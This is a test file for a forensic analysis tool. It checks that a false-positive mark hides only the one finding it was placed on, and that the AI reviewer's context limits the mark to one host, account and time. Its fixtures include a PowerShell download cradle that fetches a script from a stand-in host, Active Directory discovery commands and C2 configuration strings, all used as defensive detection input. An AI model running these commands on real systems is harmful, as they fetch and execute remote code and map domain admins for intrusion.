import { describe, expect, it } from "vitest";
import {
  applyFalsePositive,
  buildAuthorizedContextBlock,
  buildFalsePositiveContext,
  markHidesFinding,
  markerId,
  type FalsePositiveMarker,
} from "../../src/analysis/falsePositive.js";
import { falsePositiveCover } from "../../src/analysis/falsePositiveCover.js";
import { createAnonymizer, deriveKnownEntities } from "../../src/analysis/anonymize.js";
import { parseEvtxXml } from "../../src/analysis/evtxXmlImport.js";
import { redactedExportPolicy } from "../../src/analysis/redactedExport.js";
import { buildAnalystContext } from "../../src/analysis/ai/jev/jevDecomposed.js";
import { foldSynthesisDelta, type DeltaFoldContext } from "../../src/analysis/ai/synthesisMerge.js";
import { corroborateDefenderEpisodes } from "../../src/analysis/defenderEpisodes.js";
import { planFalsePositiveCascade } from "../../src/analysis/fpCascadePlan.js";
import {
  RESERVED_FINDING_ID_PREFIXES,
  WAVES_FINDING_ID,
  deltaSchema,
} from "../../src/analysis/responseSchema.js";
import { mergeDelta } from "../../src/analysis/stateMerge.js";
import {
  emptyState,
  type Finding,
  type ForensicEvent,
  type InvestigationState,
} from "../../src/analysis/stateTypes.js";
import { buildBatchMarkers, buildFalsePositiveMarker } from "../../src/routes/falsePositiveInput.js";

// #4192: rules write the same title for two acts (one host, two days, two accounts). A mark put on one
// of those findings carries the finding's id, and hides that one only.

const NOW = "2026-01-20T00:00:00.000Z";
const TITLE =
  "Discovery and credential-access commands present in logged PowerShell script content on SRV-DEMO";
const RULE_IDS = [...RESERVED_FINDING_ID_PREFIXES.map((p) => `${p}e5`), WAVES_FINDING_ID];

const finding = (id: string, title = TITLE, over: Partial<Finding> = {}): Finding => ({
  id,
  severity: "Medium",
  title,
  description: "",
  relatedIocs: [],
  mitreTechniques: [],
  sourceScreenshots: [],
  firstSeen: NOW,
  lastUpdated: NOW,
  status: "open",
  ...over,
});

const mark = (
  ref: string,
  findingId?: string,
  over: Partial<FalsePositiveMarker> = {},
): FalsePositiveMarker => ({
  id: markerId("finding", ref, findingId),
  kind: "finding",
  ref,
  reason: "authorized-test",
  note: "",
  markedAt: NOW,
  markedBy: "ana",
  ...(findingId ? { findingId } : {}),
  ...over,
});

const stateWith = (findings: Finding[], events: ForensicEvent[] = []): InvestigationState => ({
  ...emptyState("c1"),
  findings,
  forensicTimeline: events,
});
const shown = (s: InvestigationState, ...marks: FalsePositiveMarker[]): string[] =>
  applyFalsePositive(s, marks).findings.map((f) => f.id);

describe("a mark that carries a rule finding's id", () => {
  it.each(RULE_IDS)("hides %s and not another rule finding of the same title", (id) => {
    const other = `${id === WAVES_FINDING_ID ? "f-gap-" : id}9`;
    const s = stateWith([finding(id), finding(other)]);
    expect(shown(s, mark(TITLE, id))).toEqual([other]);
    expect(shown(s, mark(TITLE, id), mark(TITLE, other))).toEqual([]);
  });

  it("keeps a finding of the same id whose title says something else now", () => {
    const s = stateWith([finding("f-entrarisk-a", "Entra marks demo@example.com as confirmed compromised")]);
    expect(shown(s, mark("Entra marks demo@example.com as at risk", "f-entrarisk-a"))).toEqual([
      "f-entrarisk-a",
    ]);
  });

  it("hides an AI or Watson finding only by its exact title", () => {
    const long = "OS Credential Dumping on SRV-DEMO by CORP\\admin-demo, from 2026-01-10 08:00";
    const s = stateWith([
      finding("f-auto-a", long),
      finding("f1", "OS Credential Dumping"),
      finding("f-watson-0a1b2c3d", `${long} (approved)`),
      finding("f2", ` ${long.toUpperCase()} `),
    ]);
    expect(shown(s, mark(long, "f-auto-a"))).toEqual(["f1", "f-watson-0a1b2c3d"]);
  });

  it("does not match an untitled finding, and an empty mark matches nothing", () => {
    expect(markHidesFinding(mark(TITLE, "f-cmd-e5"), finding("f-cmd-e5", " "))).toBe(false);
    expect(markHidesFinding(mark(" ", "f-cmd-e5"), finding("f-cmd-e5"))).toBe(false);
    expect(markHidesFinding(mark(TITLE, undefined, { kind: "ioc" }), finding("f-cmd-e5"))).toBe(false);
  });
});

describe("a mark without an id matches as before", () => {
  it("hides every rule finding of that title and an AI finding by part of its title", () => {
    const s = stateWith([finding("f-cmd-e5"), finding("f-cmd-e6"), finding("f1", `Review: ${TITLE}`)]);
    expect(shown(s, mark(TITLE))).toEqual([]);
  });
});

describe("the mark a request builds", () => {
  const item = { kind: "finding", ref: TITLE, reason: "duplicate" };

  it("keeps the id of a rule finding, in the mark and in its key", () => {
    const m = buildFalsePositiveMarker({ ...item, findingId: " f-cmd-e5 " });
    expect(m?.findingId).toBe("f-cmd-e5");
    expect(m?.id).toBe(`finding:${TITLE.toLowerCase()}#f-cmd-e5`);
  });

  it.each([
    ["an AI finding", { findingId: "f1" }],
    ["a Watson finding", { findingId: "f-watson-0a1b2c3d" }],
    ["a value that is not text", { findingId: { a: 1 } }],
    ["a value that is far too long", { findingId: `f-cmd-${"x".repeat(5000)}` }],
    ["an event", { kind: "event", ref: "e5", findingId: "f-cmd-e5" }],
    ["an IOC", { kind: "ioc", ref: "192.0.2.7", findingId: "f-cmd-e5" }],
  ])("drops the id of %s", (_label, over) => {
    const m = buildFalsePositiveMarker({ ...item, ...over });
    expect(m).not.toBeNull();
    expect(m).not.toHaveProperty("findingId");
    expect(m?.id).toBe(markerId(m!.kind, m!.ref));
  });

  it("gives two findings of one title two marks", () => {
    const built = buildBatchMarkers({
      reason: "duplicate",
      items: ["f-cmd-e5", "f-cmd-e6"].map((findingId) => ({ kind: "finding", ref: TITLE, findingId })),
    });
    expect(new Set(built.map((m) => m.id)).size).toBe(2);
  });
});

// ── through the real synthesis fold ─────────────────────────────────────────────────────────────

const event = (over: Partial<ForensicEvent> & { id: string }): ForensicEvent => ({
  timestamp: "2026-01-10T08:00:00Z",
  description: "Script block logged (EID 4104)",
  severity: "Medium",
  mitreTechniques: [],
  relatedFindingIds: [],
  sourceScreenshots: [],
  asset: "SRV-DEMO",
  ...over,
});
const by = (name: string): Partial<ForensicEvent> =>
  ({
    canonical: { event: { category: "process", type: "start" }, actor: { kind: "account", name } },
  }) as Partial<ForensicEvent>;

const COMMANDS =
  "Creating Scriptblock text (1 of 1):\nnltest /dclist:lab.example.com; Get-ADUser -Filter *; Get-ADGroupMember 'Domain Admins'";
const C2 = "$server='x.example.com'; $port=443; $uri='/submit.php'; $watermark=123456";
const ADMIN = { id: "e5", ...by("CORP\\admin-demo") };
const INTRUDER = { id: "e6", timestamp: "2026-01-12T22:00:00Z", ...by("CORP\\intruder-demo") };

const defenderPair = (n: number, day: string): ForensicEvent[] => {
  const path = `C:\\Users\\Public\\tool-${n}.exe`;
  const sha256 = String(n).repeat(64);
  const at = `${day}T10:00:00.000Z`;
  return [
    event({
      id: `d${n}`,
      timestamp: at,
      description: `[control: allowed] Allow Trojan:Win32/Demo — ${path} (EID 1117, Microsoft Defender) @ SRV-DEMO`,
      sources: ["Microsoft Defender"],
      path,
      canonical: {
        event: { category: "file", type: "action", action: "Allow", outcome: "success" },
        file: { path },
        time: { normalized: at },
        defender: {
          disposition: "allowed",
          threat: "Trojan:Win32/Demo",
          detectionId: `{00000000-0000-0000-0000-00000000000${n}}`,
          eventType: "action",
          resources: [path],
          resourcesTotal: 1,
          sha256,
        },
      } as unknown as ForensicEvent["canonical"],
    }),
    event({
      id: `s${n}`,
      timestamp: `${day}T11:00:00.000Z`,
      description: `Sysmon 1 Process create: tool-${n}.exe`,
      severity: "Low",
      sources: ["Sysmon"],
      path,
      sha256,
      canonical: { event: { category: "process", type: "start" } } as unknown as ForensicEvent["canonical"],
    }),
  ];
};

async function synthesise(
  prior: InvestigationState,
  marks: FalsePositiveMarker[],
): Promise<InvestigationState> {
  const { next } = await foldSynthesisDelta(
    {
      opts: { stateStore: { load: async () => prior } } as unknown as DeltaFoldContext["opts"],
      mergeWithAliases: async (base, delta, ctx) => mergeDelta(base, delta, ctx),
    },
    {
      caseId: "c1",
      state: prior,
      delta: deltaSchema.parse({
        findings: [],
        iocs: [],
        mitreTechniques: [],
        threadsOpened: [],
        threadsClosed: [],
        timelineNote: "",
        summary: "s",
      }),
      markers: marks,
      scopedEvents: prior.forensicTimeline,
      playbookTasks: [],
    },
  );
  return next;
}

describe("two rule findings of one title, through the real synthesis fold", () => {
  it.each([
    ["script commands", [event({ ...ADMIN, message: COMMANDS }), event({ ...INTRUDER, message: COMMANDS })]],
    ["script C2 settings", [event({ ...ADMIN, message: C2 }), event({ ...INTRUDER, message: C2 })]],
    [
      "Defender records",
      corroborateDefenderEpisodes([...defenderPair(1, "2026-01-10"), ...defenderPair(2, "2026-01-12")]),
    ],
  ])("%s: the unmarked one stays in view after two more syntheses", async (_label, events) => {
    const first = await synthesise(stateWith([], events), []);
    const pair = first.findings.filter((f) => /^f-(cmd|c2cfg|defender)-/.test(f.id));
    expect(pair).toHaveLength(2);
    expect(pair[0].title).toBe(pair[1].title);

    const m = mark(pair[0].title, pair[0].id);
    const watson = finding("f-watson-0a1b2c3d", `${pair[0].title}: confirmed`, { author: "watson" });
    const second = await synthesise({ ...first, findings: [...first.findings, watson] }, [m]);
    const third = await synthesise(second, [m]);
    for (const s of [second, third]) {
      const left = shown(s, m);
      expect(left).not.toContain(pair[0].id);
      expect(left).toContain(pair[1].id);
      expect(left).toContain(watson.id);
    }
  });

  it("shows the finding again when a later import changes what it is made of", async () => {
    const first = await synthesise(stateWith([], [event({ ...ADMIN, id: "9e3", message: COMMANDS })]), []);
    const [f] = first.findings;
    const m = mark(f.title, f.id);
    expect(shown(first, m)).toEqual([]);
    const events = [
      ...first.forensicTimeline,
      event({ ...ADMIN, id: "10e1", timestamp: "2026-01-10T09:00:00Z", message: COMMANDS }),
    ];
    const next = await synthesise({ ...first, forensicTimeline: events }, [m]);
    expect(shown(next, m)).toContain("f-cmd-10e1");
  });
});

// #4212: from the log text on, not from hand-made rows. The account is only in the System block's SID.
describe("one script run by two accounts on one day, from the imported log", () => {
  const SID_A = "S-1-5-21-1000000001-1000000002-1000000003-1104";
  const SID_B = "S-1-5-21-1000000001-1000000002-1000000003-1105";
  const record = (sid: string, time: string, number: number, script: string): string =>
    `<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
<System><Provider Name="Microsoft-Windows-PowerShell"/><EventID>4104</EventID>
<TimeCreated SystemTime="2026-01-10T${time}Z"/><EventRecordID>${number}</EventRecordID>
<Channel>Microsoft-Windows-PowerShell/Operational</Channel><Computer>SRV-DEMO</Computer>
<Security UserID="${sid}"/></System><EventData><Data Name="ScriptBlockText">${script}</Data></EventData></Event>`;
  const CRADLE = "IEX (New-Object Net.WebClient).DownloadString('http://files.example.com/a.ps1')";

  it.each([
    ["commands", "f-cmd-", `${CRADLE}; nltest /dclist:lab.example.com; Get-ADGroupMember 'Domain Admins'`],
    ["C2 settings", "f-c2cfg-", `${CRADLE}; ${C2}`],
  ])("%s: a mark on one leaves the other in view", async (_label, prefix, script) => {
    const xml = [record(SID_A, "08:00:00", 1, script), record(SID_B, "09:00:00", 2, script)].join("");
    const rows = parseEvtxXml(`<Events>${xml}</Events>`).events.map((e, i) =>
      event({ ...e, id: `e${i + 1}` }),
    );
    expect(rows.map((e) => e.severity)).toEqual(["Medium", "Medium"]);

    const first = await synthesise(stateWith([], rows), []);
    const pair = first.findings.filter((f) => f.id.startsWith(prefix));
    expect(pair).toHaveLength(2);
    expect(pair[0].title).toBe(pair[1].title);

    const m = mark(pair[0].title, pair[0].id);
    const next = await synthesise(first, [m]);
    expect(shown(next, m)).not.toContain(pair[0].id);
    expect(shown(next, m)).toContain(pair[1].id);

    const told = buildFalsePositiveContext([m], falsePositiveCover(next, [m]));
    expect(told).toContain(`account ${SID_A}`);
    expect(told).not.toContain(SID_B);
    const masked = createAnonymizer(redactedExportPolicy(), deriveKnownEntities(next));
    expect(masked.apply(`${told}\n${pair[1].description}`)).not.toMatch(/S-1-5-21/);
  });
});

describe("a key question that rests on the other finding", () => {
  it("does not reopen", () => {
    const question = (id: string, findingId: string) => ({
      id,
      question: id,
      status: "answered" as const,
      answer: "yes",
      pointer: "",
      relatedFindingIds: [findingId],
    });
    const s: InvestigationState = {
      ...stateWith([finding("f-cmd-e5"), finding("f-cmd-e6")]),
      keyQuestions: [question("q5", "f-cmd-e5"), question("q6", "f-cmd-e6")],
    };
    const { affected } = planFalsePositiveCascade(s, [mark(TITLE, "f-cmd-e5")]);
    expect(affected.questions.map((q) => q.id)).toEqual(["q5"]);
  });
});

// ── what the AI is told ─────────────────────────────────────────────────────────────────────────

describe("the lists of marks given to the AI", () => {
  const s = stateWith(
    [finding("f-cmd-e5"), finding("f-cmd-e6"), finding("f1", "Beacon to 192.0.2.9")],
    [
      event({ ...ADMIN, relatedFindingIds: ["f-cmd-e5"] }),
      event({ ...ADMIN, id: "e7", timestamp: "2026-01-10T08:20:00Z", relatedFindingIds: ["f-cmd-e5"] }),
      event({ ...INTRUDER, relatedFindingIds: ["f-cmd-e6"] }),
    ],
  );
  const m = mark(TITLE, "f-cmd-e5", { note: "change window" });
  const lists = (state: InvestigationState, marker: FalsePositiveMarker): string[] => {
    const cover = falsePositiveCover(state, [marker]);
    return [
      buildFalsePositiveContext([marker], cover),
      buildAuthorizedContextBlock([marker], cover),
      buildAnalystContext([marker], (t) => t, cover),
    ];
  };

  it("name the marked act's host, account and time, and say another act is not covered", () => {
    for (const text of lists(s, m)) {
      expect(text).toContain("covers only host SRV-DEMO, account CORP\\admin-demo");
      expect(text).toContain("2026-01-10 08:00 to 2026-01-10 08:20 UTC");
      expect(text).toContain("the same wording for another account, host or time is NOT covered");
      expect(text).toContain("change window");
      expect(text).not.toContain("intruder-demo");
    }
  });

  it("keep the facts and the limit inside the short record of the Jev review", () => {
    const host = "srv-demo-files-01.branch-office.example.com";
    const long = stateWith(
      [finding("f-cmd-e5", TITLE.replace("SRV-DEMO", host))],
      [event({ ...ADMIN, asset: host, relatedFindingIds: ["f-cmd-e5"] })],
    );
    const title = long.findings[0].title;
    const [, , jev] = lists(long, mark(title, "f-cmd-e5", { note: "n".repeat(500) }));
    expect(jev.length).toBeLessThanOrEqual(400);
    expect(jev).toContain(`host ${host}, account CORP\\admin-demo, 2026-01-10 08:00 UTC`);
    expect(jev).toContain("NOT covered");
  });

  it("never print an account name that no row text shows", () => {
    const bare = stateWith(
      [finding("f-cmd-e5")],
      [event({ id: "e5", ...by("zorbaq"), relatedFindingIds: ["f-cmd-e5"] })],
    );
    for (const text of lists(bare, m)) {
      expect(text).not.toContain("zorbaq");
      expect(text).toContain("host SRV-DEMO");
    }
  });

  it("read the rows a finding cites itself as well", () => {
    const cited = stateWith([finding("f-auto-e5", TITLE, { relatedEventIds: ["e5"] })], [event(ADMIN)]);
    expect(lists(cited, mark(TITLE, "f-auto-e5"))[0]).toContain("host SRV-DEMO");
  });

  it("say that a mark covers one finding even when that finding is not in the case now", () => {
    for (const text of lists(s, mark(TITLE, "f-cmd-gone"))) {
      expect(text).toContain("covers one finding only");
      expect(text).toContain("NOT covered");
    }
  });

  it("cover every finding an older mark hides", () => {
    const [text] = lists(s, mark(TITLE));
    expect(text).toContain("CORP\\admin-demo");
    expect(text).toContain("CORP\\intruder-demo");
  });

  it("leave the line of a mark on an AI finding as it was", () => {
    const ai = mark("Beacon to 192.0.2.9", undefined, { note: "lab" });
    const [excluded, sanctioned, jev] = lists(s, ai);
    expect(excluded.split("\n").at(-1)).toBe("- finding: Beacon to 192.0.2.9 [authorized-test] — lab");
    expect(sanctioned.split("\n").at(-1)).toBe("- [authorized-test] finding: Beacon to 192.0.2.9 — lab");
    expect(jev).toBe("- finding: Beacon to 192.0.2.9 [authorized-test] — lab");
  });
});
